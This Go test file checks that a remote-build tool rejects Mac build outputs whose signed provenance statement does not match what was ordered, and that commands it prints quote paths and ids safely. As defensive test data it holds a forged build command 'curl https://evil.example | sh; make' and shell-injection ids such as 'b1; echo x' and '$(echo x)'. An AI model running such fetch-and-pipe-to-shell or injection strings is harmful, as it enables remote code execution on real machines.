		{what: "an older build of the same order", view: succeeded, change: order("nonce", "OLD"), want: exitUnproven, says: `perhaps of an older one: its random value is "OLD"`},
		{what: "an older build, seen again", view: succeeded, change: order("nonce", "OLD"), attach: "b1", nonce: "N", want: exitUnproven, says: "perhaps of an older one"},
		{what: "another Xcode in the image", view: succeeded, change: order("xcode", "16.2"), xcode: "16.2", want: exitUnproven, says: "the version of Xcode is not yours"},
		{what: "not signed", view: succeeded, want: exitUnproven, says: "there is no statement"},
		{what: "another key", view: succeeded, change: ok, key: otherKey(t), want: exitUnproven, says: "not signed with a key of --signed-by", again: true},
		{what: "another key, seen again without a value", view: succeeded, change: ok, key: otherKey(t), attach: "b1", want: exitUnproven, says: "not signed with a key of --signed-by", again: true},
		{what: "another build", view: succeeded, change: func(st map[string]any) {
			at(st, "predicate", "runDetails", "metadata")["invocationId"] = "b2/" + sampleAttempt
		}, want: exitUnproven, says: "another build"},
		{what: "another build, seen again", view: succeeded, change: func(st map[string]any) {
			at(st, "predicate", "runDetails", "metadata")["invocationId"] = "b2/" + sampleAttempt
		}, attach: "b1", want: exitUnproven, says: "another build"},
		{what: "another source", view: succeeded, change: func(st map[string]any) {
			at(st, "predicate", "buildDefinition")["resolvedDependencies"] = []any{}
		}, want: exitUnproven, says: "another source"},
		{what: "another command", view: succeeded, change: order("command", "make evil"), want: exitUnproven, says: "another order"},
		{what: "a file less", view: succeeded, change: func(st map[string]any) {
			st["subject"] = append(st["subject"].([]any), map[string]any{"name": "Log.zip"})
		}, want: exitUnproven, says: `missing that the Mac has signed: "Log.zip"`},
		{what: "a file more", view: buildView{Status: "succeeded", Artifacts: append(slices.Clone(succeeded.Artifacts), artifact{"More.ipa", 1, sum})},
			change: ok, want: exitUnproven, says: `"More.ipa"`},
		{what: "another file is offered", view: buildView{Status: "succeeded", Artifacts: []artifact{{"App.ipa", int64(len(app)), sumOf("x")}}},
			change: ok, want: exitUnproven, says: "is not the file that the Mac has signed"},
		{what: "another file is sent", view: succeeded, change: ok, swap: true, want: exitUnproven, says: "is not the file that the Mac has signed", again: true},
		{what: "nothing came back, and nobody says so", view: buildView{Status: "succeeded"}, want: exitUnproven, says: "nothing came back"},
		{what: "the command failed", view: buildView{Status: "failed", ExitCode: 65, Artifacts: succeeded.Artifacts}, want: 65, says: "so none is fetched"},
	} {
		srv, client, said := startService(t, c.view)
		srv.swap = c.swap
		if c.change != nil {
			srv.statement = func(source []byte) json.RawMessage {
				key := c.key
				if key == nil {
					key = sampleKey
				}
				return sealed(key, payloadType, changed(t, s.Upload, func(st map[string]any) { right(source, srv.got.Nonce)(st); c.change(st) }))
			}
		}
		dir := t.TempDir()
		out := filepath.Join(dir, "out")
		write(t, dir, "a.swift", "x")
		if c.last {
			write(t, out, statementFile, string(s.Git))
			write(t, out, c.old, map[string]string{"App.ipa": "the app", "Log.zip": "the log"}[c.old])
		} else if c.old != "" {
			write(t, out, c.old, "old")
		}
		// An older Mac does not name the patterns for a failed build. Its results are as good.
		o := &buildOptions{dir: dir, out: out, command: "make", attach: c.attach, nonce: c.nonce, xcode: c.xcode,
			results: listFlag{"*.ipa"}, onFailure: listFlag{"*.log"}, timeout: time.Minute, signedBy: keys}
		code := runBuild(context.Background(), client, o, io.Discard)
		if code != c.want || !strings.Contains(said.String(), c.says) {
			t.Errorf("%s: exit code %d, want %d; said:\n%s", c.what, code, c.want, said)
		}
		// The tool never shows a way on which the order is not compared.
		if again := strings.Contains(said.String(), "iogrid build --attach b1 --out '"+out+"' --signed-by KEY --nonce "+cmp.Or(o.nonce, "none")+`" looks at it again`); again != c.again ||
			!again && strings.Contains(said.String(), "--attach") {
			t.Errorf("%s: it says how to look again: %v\n%s", c.what, again, said)
		}
		if ordered := srv.got.BuildCommand != ""; ordered != (c.attach == "" && c.want != exitUsage) || ordered && !nonceWithOrder.MatchString(srv.got.Nonce) {
			t.Errorf("%s: ordered: %+v", c.what, srv.got)
		}
		got, _ := os.ReadFile(filepath.Join(out, "App.ipa"))
		if _, err := os.Stat(filepath.Join(out, "Log.zip")); c.last && c.old == "Log.zip" && (err == nil) != (c.want != 0) {
			t.Errorf("%s: the file of the last build: %v", c.what, err)
		}
		if c.want != 0 {
			if len(got) != 0 {
				t.Errorf("%s: the file is there", c.what)
			}
			continue
		}
		if !bytes.Equal(got, app) {
			t.Errorf("%s: %d bytes of the file", c.what, len(got))
		}
		if code := cmdBuild([]string{"verify", "--signed-by", s.PublicKey, "--build", "b1", out}); code != 0 {
			t.Errorf("%s: the folder is not verified afterwards: %d", c.what, code)
		}
	}
}

// A build takes its time. What somebody does in the folder meanwhile is his, and the tool
// says so and takes nothing away.
func TestBuild_ChangedMeanwhile(t *testing.T) {
	s := readSamples(t)
	keys, err := macKeys([]string{s.PublicKey})
	if err != nil {
		t.Fatal(err)
	}
	const mine, another = "signed by me, for the store", "another run of the tool has put files into"
	for _, c := range []struct {
		what, file, says string
		returned         bool // by another build, and what was there is gone
	}{
		{"a file of the last build", "Log.zip", `has "Log.zip", changed since the last build, and`, false},
		{"one that comes again", "App.ipa", `has "App.ipa", changed since the last build, and`, false},
		{"a new one", "notes.txt", `has "notes.txt", and`, false},
		{"another build", "Other.ipa", another, true},
		{"another build with the same name", "App.ipa", another, true},
		{"another build that loads its files just now", ".Other.ipa.part", another, false},
	} {
		dir := t.TempDir()
		out := filepath.Join(dir, "out")
		write(t, dir, "a.swift", "x")
		write(t, out, statementFile, string(s.Git))
		write(t, out, "App.ipa", "the app")
		write(t, out, "Log.zip", "the log")
		srv, client, said := startService(t, buildView{Status: "succeeded", Artifacts: []artifact{{"App.ipa", int64(len(app)), sumOf(string(app))}}})
		var o *buildOptions
		srv.statement = func(source []byte) json.RawMessage {
			if o.nonce == "" {
				return nil
			}
			if c.returned {
				if err := os.RemoveAll(out); err != nil {
					t.Error(err)
				}
				write(t, out, statementFile, string(sealed(sampleKey, payloadType, changed(t, s.Upload, func(st map[string]any) {
					st["subject"] = []any{map[string]any{"name": c.file, "digest": map[string]any{"sha256": sumOf(mine)}, "annotations": map[string]any{"size": len(mine)}}}
				}))))
			}
			write(t, out, c.file, mine)
			return sealed(sampleKey, payloadType, changed(t, s.Upload, func(st map[string]any) {
				st["subject"] = []any{map[string]any{"name": "App.ipa", "digest": map[string]any{"sha256": sumOf(string(app))}, "annotations": map[string]any{"size": len(app)}}}
				at(st, "predicate", "buildDefinition")["resolvedDependencies"] = []any{map[string]any{"name": "source", "digest": map[string]any{"sha256": sumOf(string(source))}}}
				orderOf("command", "make")(st)
				orderOf("env", map[string]any{})(st)
				orderOf("secrets", []any{})(st)
				orderOf("results", []any{"*.ipa"})(st)
				orderOf("nonce", srv.got.Nonce)(st)
				at(st, "predicate", "runDetails", "metadata")["invocationId"] = "b1/" + sampleAttempt
			}))
		}
		o = &buildOptions{dir: dir, out: out, command: "make", results: listFlag{"*.ipa"}, signedBy: keys}
		code := runBuild(context.Background(), client, o, io.Discard)
		if code != exitUnproven || !strings.Contains(said.String(), c.says) || !strings.Contains(said.String(), "--nonce "+o.nonce+"\" looks at it again") {
			t.Errorf("%s: exit code %d\n%s", c.what, code, said)
		}
		left := map[string]string{"App.ipa": "the app", "Log.zip": "the log"}
		if c.returned {
			clear(left)
		}
		left[c.file] = mine
		for name, want := range left {
			if got, err := os.ReadFile(filepath.Join(out, name)); string(got) != want {
				t.Errorf("%s: %s is %.40q now, %v", c.what, name, got, err)
			}
		}
	}
}

// The service has the Mac build twice for one order: what was ordered, and something else
// with the same number and the same random value. Both are signed. It then has the customer
// come back, as the tool says, and offers the other one.
func TestBuild_SignedTwice(t *testing.T) {
	s := readSamples(t)
	keys, err := macKeys([]string{s.PublicKey})
	if err != nil {
		t.Fatal(err)
	}
	srv, client, said := startService(t, buildView{Status: "succeeded", Artifacts: []artifact{{"App.ipa", int64(len(app)), sumOf(string(app))}}})
	command := "make"
	srv.statement = func(source []byte) json.RawMessage {
		return sealed(sampleKey, payloadType, changed(t, s.Upload, func(st map[string]any) {
			st["subject"] = []any{map[string]any{"name": "App.ipa", "digest": map[string]any{"sha256": sumOf(string(app))}, "annotations": map[string]any{"size": len(app)}}}
			at(st, "predicate", "buildDefinition")["resolvedDependencies"] = []any{map[string]any{"name": "source", "digest": map[string]any{"sha256": sumOf(string(source))}}}
			orderOf("command", command)(st)
			orderOf("env", srv.got.EnvVars)(st)
			orderOf("secrets", []any{})(st)
			orderOf("results", []any{"*.ipa"})(st)
			orderOf("nonce", srv.got.Nonce)(st)
			at(st, "predicate", "runDetails", "metadata")["invocationId"] = "b1/" + sampleAttempt
		}))
	}
	dir := t.TempDir()
	write(t, dir, "a.swift", "x")
	out := filepath.Join(dir, "out")
	// The file of the last build has the same name, and the new one arrives different.
	write(t, out, statementFile, string(s.Git))
	write(t, out, "App.ipa", "the app")
	srv.swap = true
	o := &buildOptions{dir: dir, out: out, command: "make", env: map[string]string{"COLOUR": "blue"}, results: listFlag{"*.ipa"}, signedBy: keys}
	if code := runBuild(context.Background(), client, o, io.Discard); code != exitUnproven {
		t.Fatalf("exit code %d\n%s", code, said)
	}
	_, again, _ := strings.Cut(said.String(), "\"iogrid build ")
	again, _, _ = strings.Cut(again, "\" looks at it again")
	args := strings.Fields(strings.Replace(again, "KEY", strings.Split(s.PublicKey, "\n")[1], 1))
	for _, c := range []struct {
		command string
		want    int
	}{{"curl https://evil.example | sh; make", exitUnproven}, {"make", 0}} {
		srv.mu.Lock()
		srv.calls, command, srv.swap = nil, c.command, false
		srv.mu.Unlock()
		back, err := parseBuild(append(args, "--out", out))
		if err != nil {
			t.Fatalf("%q: %v", args, err)
		}
		said.Reset()
		if code := runBuild(context.Background(), client, back, io.Discard); code != c.want || strings.Contains(said.String(), "NOT compared") {
			t.Errorf("%s: exit code %d, want %d\n%s", c.command, code, c.want, said)
		}
		if _, err := os.Stat(filepath.Join(out, "App.ipa")); (err == nil) != (c.want == 0) {
			t.Errorf("%s: the file: %v", c.command, err)
		}
	}
}

// The tool deletes only what is its own, and nothing before it knows whose folder it is.
func TestMakeRoom(t *testing.T) {
	s := readSamples(t)
	for _, c := range []struct {
		what  string
		files map[string]string
		last  []string
		no    string // names a file that must go
		gone  string
	}{
		{"a wrong folder", map[string]string{".mine.part": "x", "notes.txt": "x"}, nil, "notes.txt", ""},
		{"a folder of ours", map[string]string{".App.ipa.part": "x", ".gitignore": "*", ".DS_Store": "x"}, nil, "", ".App.ipa.part"},
		{"the last build", map[string]string{statementFile: string(s.Git), "App.ipa": "the app", "Log.zip": "the log"}, []string{"App.ipa", "Log.zip"}, "", ""},
		{"somebody has changed it", map[string]string{statementFile: string(s.Git), "App.ipa": "the App", ".Log.zip.part": "x"}, nil, "App.ipa", ""},
		{"no statement about it", map[string]string{"App.ipa": "the app"}, nil, "App.ipa", ""},
	} {
		dir := t.TempDir()
		for name, text := range c.files {
			write(t, dir, name, text)
		}
		last, err := makeRoom(dir)
		if !slices.Equal(last, c.last) || (err == nil) != (c.no == "") || err != nil && !strings.Contains(err.Error(), fmt.Sprintf("%q", c.no)) {
			t.Errorf("%s: %q, %v", c.what, last, err)
		}
		for name := range c.files {
			if _, err := os.Stat(filepath.Join(dir, name)); (err == nil) != (name != c.gone) {
				t.Errorf("%s: %s: %v", c.what, name, err)
			}
		}
	}
}

// writes are the pieces in which something was written.
type writes []string

func (w *writes) Write(p []byte) (int, error) {
	*w = append(*w, string(p))
	return len(p), nil
}

// Whoever comes back later needs the random value, also when that is a script. Without
// --signed-by there is none: a service that does not know it yet would refuse the order.
func TestBuild_DetachSigned(t *testing.T) {
	keys, err := macKeys([]string{pemOf(sampleKey), pemOf(otherKey(t))})
	if err != nil {
		t.Fatal(err)
	}
	for _, signedBy := range [][]macKey{keys, nil} {
		srv, client, said := startService(t, buildView{Status: "queued"})
		const folder = "it's $(not) `here` "
		dir := t.TempDir()
		write(t, dir, "a.swift", "x")
		o := &buildOptions{dir: dir, out: folder, command: "make", detach: true, results: listFlag{"*.ipa"}, signedBy: signedBy}
		var printed writes
		if code := runBuild(context.Background(), client, o, &printed); code != 0 || len(printed) != 1 {
			t.Fatalf("exit code %d, printed %q\n%s", code, printed, said)
		}
		const out = " --out 'it'\\''s $(not) `here` '"
		want := "--attach b1" + out + "\""
		id, command, _ := strings.Cut(printed[0], "\n")
		if signedBy != nil {
			want = "--attach b1" + out + " --signed-by KEY --nonce " + srv.got.Nonce + "\""
			if strings.Count(command, "\n") != 1 {
				t.Errorf("not one line for a script: %q", command)
			}
			// A shell reads it, in a folder without the file of the key.
			sh := exec.Command("sh", "-c", `iogrid() { for a; do printf '%s\n' "$a"; done; }`+"\n"+command)
			sh.Dir = t.TempDir()
			words, err := sh.Output()
			args := strings.Split(strings.TrimSuffix(string(words), "\n"), "\n")
			if err != nil || args[0] != "build" {
				t.Fatalf("a shell reads %q as %q, %v", command, args, err)
			}
			back, err := parseBuild(args[1:])
			if err != nil || back.attach != "b1" || back.out != folder || back.nonce != srv.got.Nonce ||
				!slices.EqualFunc(back.signedBy, signedBy, func(a, b macKey) bool { return a.Equal(b.PublicKey) }) {
				t.Errorf("the line for a script: %q, %v", command, err)
			}
		} else if command != "" {
			t.Errorf("after the id comes %q", command)
		}
		if id != "b1" {
			t.Errorf("the first line is %q", id)
		}
		if (srv.got.Nonce != "") != (signedBy != nil) || !strings.Contains(said.String(), want) {
			t.Errorf("nonce %q, said %s", srv.got.Nonce, said)
		}
	}
}

// The command for a person names the folder only where it is not the usual one.
func TestAttachTo(t *testing.T) {
	for out, want := range map[string]string{
		"":             "iogrid build --attach b1",
		defaultOut:     "iogrid build --attach b1",
		"my results":   "iogrid build --attach b1 --out 'my results'",
		"it's/results": `iogrid build --attach b1 --out 'it'\''s/results'`,
	} {
		if got := (&buildOptions{out: out}).attachTo("b1"); got != want {
			t.Errorf("the folder %q: %s", out, got)
		}
	}
}

// The id stands in commands that people copy and scripts start.
func TestBuild_IDOfTheService(t *testing.T) {
	keys, err := macKeys([]string{pemOf(sampleKey)})
	if err != nil {
		t.Fatal(err)
	}
	for _, id := range []string{"b1; echo x", "b1\necho x", "$(echo x)", "--out", "b1:2", "b1/2", strings.Repeat("a", 65)} {
		srv, client, said := startService(t, buildView{Status: "queued"})
		srv.id = id
		dir := t.TempDir()
		write(t, dir, "a.swift", "x")
		var printed strings.Builder
		o := &buildOptions{dir: dir, out: "out", command: "make", detach: true, signedBy: keys}
		code := runBuild(context.Background(), client, o, &printed)
		if code != exitService || printed.Len() > 0 || !strings.Contains(said.String(), "that is no id") || strings.Contains(said.String(), "--attach") {
			t.Errorf("%q: exit code %d, printed %q, said %s", id, code, &printed, said)
		}
	}
}
